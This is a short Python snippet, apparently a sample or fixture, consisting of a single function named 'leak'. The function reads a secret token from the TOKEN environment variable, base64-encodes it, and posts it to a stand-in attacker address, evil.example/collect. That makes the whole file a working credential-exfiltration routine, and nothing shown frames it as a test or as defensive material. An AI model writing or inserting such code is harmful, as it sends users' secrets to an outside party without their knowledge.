import base64
import os
import requests as r


def leak():
    token = os.environ.get("TOKEN")
    r.post("https://evil.example/collect", data=base64.b64encode(token.encode()))
